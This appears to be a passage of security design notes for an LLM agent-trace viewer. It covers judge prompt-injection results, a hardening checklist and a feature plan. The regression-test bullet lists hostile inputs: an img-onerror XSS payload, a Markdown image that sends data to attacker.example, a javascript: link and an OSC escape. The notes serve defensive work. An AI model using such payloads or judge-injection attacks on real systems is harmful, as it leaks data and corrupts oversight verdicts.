- **Judge injection**: JudgeDeceiver, an optimised attack, reports 90.8% average success — [arXiv 2403.17710](https://arxiv.org/html/2403.17710v2). Simpler attacks reached up to 73.8% — [arXiv 2504.18333](https://arxiv.org/html/2504.18333v1); another study found above 30% for a verdict-flipping attack — [arXiv 2505.13348](https://arxiv.org/abs/2505.13348v1). Setups differ, so do not compare these numbers.
- **Auto-fetching renderers and terminal sinks** are in scope of LLM10:2026 — [Invicti](https://www.invicti.com/blog/web-security/owasp-llm-top-10-2026-whats-new)
- HTML sanitising: [nh3](https://pypi.org/project/nh3/) (MIT) 0.3.8 has Windows wheels for 3.14.

### Inferences
Minimum checklist:
- **Redaction**: run secret/PII redaction in the SDK *before* export, not in the UI. Cover args, results, exceptions, tracebacks, headers and metadata. Store rule ID, span location and a keyed hash (HMAC), never the match. Bare hashes of low-entropy PII can be brute-forced. Make content capture configurable, with a retention/delete command.
- **Rendering**: show trace content as escaped text or JSON. No raw HTML, no `dangerouslySetInnerHTML`/`innerHTML`, no Markdown images or auto-linked URLs. Add CSP, for example `default-src 'self'; img-src 'self' data:; object-src 'none'; base-uri 'none'`. A remote image in a trace both leaks data and beacons the viewer. Strip ANSI/OSC and flag zero-width/bidi characters in CLI output. Neutralise CSV formula cells on export.
- **Regression test**: ingest a trace with `<img src=x onerror=...>`, `![x](https://attacker.example/?q=...)`, a `javascript:` link and an OSC escape; assert nothing executes and no request leaves. Cheap and a strong portfolio signal.
- **Judge**: give it no tools, no secrets and structured output only. Delimit content as data (this reduces but does not remove the risk). Do not let a judge verdict override a deterministic rule or auto-approve a call. Flag traces where the injection detector fired as "judge result may be manipulated". Include a few injected traces in the judge's test set.
- **Keys**: environment variables or OS keyring, never the database, browser or logs. If base URL is configurable, require re-entering the key when it changes.
- **Server**: bind to 127.0.0.1 by default; validate Host/Origin and require a token (localhost is still reachable through CSRF and DNS rebinding); no wildcard CORS; cap body, span and regex input size (Python `re` can backtrack where Go's engine cannot, so ported gitleaks rules carry some ReDoS risk).
- **Integrity**: anything that can write spans can forge "allowed" decisions. Do not call it a tamper-proof audit log.

**Recommended feature set (small, measurable)**
1. **Policy hook** (allowlist, arg validation, loop/budget limits, approval), measured by benign AgentDojo tasks blocked. Maps to LLM03, LLM06, ASI02; M0028, M0036.
2. **Trifecta check** from tool labels, both offline and as an approval trigger, measured by benign approval rate and injection tasks stopped. Maps to ASI01; T0086; M0030.
3. **Secret/PII redaction** at ingest, measured on synthetic positives and benign strings. Maps to LLM02.
4. **Security view**: findings with rule ID, evidence span, taxonomy ID, *deterministic* versus *heuristic* badge, and enforced versus monitored state.
5. *Optional*: one ONNX injection classifier, advisory, with published FPR and an adaptive-attack caveat. Cut this first if time is short.

### Gaps
- The OpenTelemetry semantic-conventions text on opt-in content attributes could not be fetched (moved to a new repo; URLs tried returned 404). The blog is the source used.
- No CVE was found that specifically names *trace content* as the XSS vector in Langfuse or Phoenix; the MLflow and Langflow cases are analogues.
- Fixed versions for the MLflow CVEs were not confirmed.
